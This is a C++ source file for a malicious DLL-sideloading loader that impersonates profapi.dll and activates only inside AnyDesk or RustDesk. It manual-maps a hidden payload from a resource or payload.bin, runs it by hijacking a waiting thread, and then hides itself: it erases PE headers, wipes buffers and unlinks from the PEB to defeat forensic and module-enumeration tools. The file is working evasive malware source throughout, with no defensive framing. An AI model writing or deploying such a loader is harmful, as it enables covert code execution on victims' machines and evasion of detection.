/*
 * dllmain.cpp – Entry point for the sideloaded profapi.dll proxy.
 *
 * Execution flow (DLL_PROCESS_ATTACH):
 *
 *   1. Safety check – verify we are hosted in AnyDesk.exe or
 *      RustDesk.exe.  If not, silently return TRUE (no-op).
 *
 *   2. Locate the raw PE payload.  The payload is expected to be
 *      embedded as RT_RCDATA resource with ID 101, or alternatively
 *      as a file named "payload.bin" next to this DLL.
 *
 *   3. Manual-map the payload:
 *        a. Copy sections into a fresh RWX allocation.
 *        b. Apply base-relocation fixups.
 *        c. Walk the IAT and resolve every import.
 *
 *   4. Waiting Thread Hijacking:
 *        a. Enumerate threads in this process via
 *           NtQuerySystemInformation(SystemProcessInformation).
 *        b. Pick a thread in Waiting / WrQueue state.
 *        c. SuspendThread → GetThreadContext → read RSP.
 *        d. Build a small trampoline that calls DllMain of the
 *           mapped payload, then returns to the original address.
 *        e. Overwrite [RSP] with the trampoline VA.
 *        f. ResumeThread.
 *
 *   5. Anti-forensics:
 *        a. SecureZeroMemory all temporary buffers.
 *        b. Erase the PE headers of the mapped image.
 *        c. Unlink *this* DLL (profapi.dll) from the PEB.
 */

#include "scrubber.h"
#include "mapper.h"
#include "wth.h"
#include "ntdefs.h"

#include <cstring>

/* ------------------------------------------------------------------ */
/*  Resource / file payload helpers                                    */
/* ------------------------------------------------------------------ */

#define PAYLOAD_RESOURCE_ID 101

/* Attempt to load the payload from an embedded RT_RCDATA resource.   */
static bool LoadPayloadFromResource(HMODULE hSelf,
                                    const uint8_t **ppData,
                                    size_t *pSize)
{
    HRSRC hRes = FindResourceW(hSelf, MAKEINTRESOURCEW(PAYLOAD_RESOURCE_ID),
                               RT_RCDATA);
    if (!hRes)
        return false;

    HGLOBAL hGlob = LoadResource(hSelf, hRes);
    if (!hGlob)
        return false;

    *pSize = SizeofResource(hSelf, hRes);
    *ppData = static_cast<const uint8_t *>(LockResource(hGlob));
    return (*ppData != nullptr && *pSize > 0);
}

/* Attempt to load the payload from a file next to this DLL.          */
static uint8_t *LoadPayloadFromFile(HMODULE hSelf, size_t *pSize)
{
    wchar_t dllPath[MAX_PATH] = { 0 };
    if (GetModuleFileNameW(hSelf, dllPath, MAX_PATH) == 0)
        return nullptr;

    /* Replace the DLL filename with "payload.bin". */
    wchar_t *last = dllPath;
    for (wchar_t *p = dllPath; *p; ++p) {
        if (*p == L'\\' || *p == L'/')
            last = p + 1;
    }
    wcscpy_s(last, MAX_PATH - (last - dllPath), L"payload.bin");

    HANDLE hFile = CreateFileW(dllPath, GENERIC_READ, FILE_SHARE_READ,
                               nullptr, OPEN_EXISTING,
                               FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE)
        return nullptr;

    LARGE_INTEGER fileSize;
    if (!GetFileSizeEx(hFile, &fileSize) || fileSize.QuadPart == 0) {
        CloseHandle(hFile);
        return nullptr;
    }

    *pSize = static_cast<size_t>(fileSize.QuadPart);

    uint8_t *buf = static_cast<uint8_t *>(
        VirtualAlloc(nullptr, *pSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!buf) {
        CloseHandle(hFile);
        return nullptr;
    }

    DWORD bytesRead = 0;
    BOOL ok = ReadFile(hFile, buf, static_cast<DWORD>(*pSize), &bytesRead, nullptr);
    CloseHandle(hFile);

    if (!ok || bytesRead != *pSize) {
        scrubber::WipeBuffer(buf, *pSize, true);
        return nullptr;
    }

    return buf;
}

/* ------------------------------------------------------------------ */
/*  Orchestration – called from DllMain on DLL_PROCESS_ATTACH          */
/* ------------------------------------------------------------------ */

static void Execute(HMODULE hSelf)
{
    /* ---- 1. Safety gate ----------------------------------------- */
    if (!scrubber::IsAllowedHost())
        return;   /* Not AnyDesk or RustDesk – silently bail.         */

    /* ---- 2. Locate the raw PE payload --------------------------- */
    const uint8_t *payloadData = nullptr;
    size_t          payloadSize = 0;
    uint8_t        *fileBuf     = nullptr;   /* set if loaded from file */

    if (!LoadPayloadFromResource(hSelf, &payloadData, &payloadSize)) {
        fileBuf = LoadPayloadFromFile(hSelf, &payloadSize);
        if (!fileBuf)
            return;   /* No payload found.                            */
        payloadData = fileBuf;
    }

    /* ---- 3. Manual-map the payload ------------------------------ */
    mapper::MappedImage img;
    bool mapped = mapper::MapRawPe(payloadData, payloadSize, img);

    /* Wipe the raw payload buffer if it was heap-allocated.          */
    if (fileBuf) {
        scrubber::WipeBuffer(fileBuf, payloadSize, true);
        fileBuf     = nullptr;
        payloadData = nullptr;
    }

    if (!mapped || !img.entry_point)
        return;

    /* ---- 4. Waiting Thread Hijacking ---------------------------- */
    wth::HijackContext hctx;

    if (!wth::FindAndHijack(img.entry_point, img.base, hctx)) {
        /*
         * Fallback: if no WrQueue thread is available (very early in
         * process life, or single-threaded host), call the entry
         * point directly on this thread.  Less stealthy but ensures
         * the payload still runs.
         */
        mapper::CallEntryPoint(img, DLL_PROCESS_ATTACH);
    }

    /*
     * Give the hijacked thread a moment to execute the trampoline
     * before we start scrubbing.  200 ms is a generous window –
     * the WrQueue thread typically wakes within microseconds of
     * being resumed.
     */
    Sleep(200);

    /* ---- 5. Anti-forensics -------------------------------------- */

    /* 5a. Clean up the trampoline allocation. */
    wth::Cleanup(hctx);

    /* 5b. Erase the PE headers of the mapped image.                 */
    scrubber::EraseHeaders(img.base);

    /* 5c. Unlink *this* DLL (profapi.dll) from the PEB so that
     *     module-enumeration tools no longer see us.                 */
    scrubber::UnlinkFromPeb(static_cast<PVOID>(hSelf));
}

/* ------------------------------------------------------------------ */
/*  DllMain                                                            */
/* ------------------------------------------------------------------ */

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved)
{
    (void)lpReserved;

    switch (dwReason) {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);
        Execute(hModule);
        break;

    case DLL_PROCESS_DETACH:
        break;
    }

    return TRUE;
}
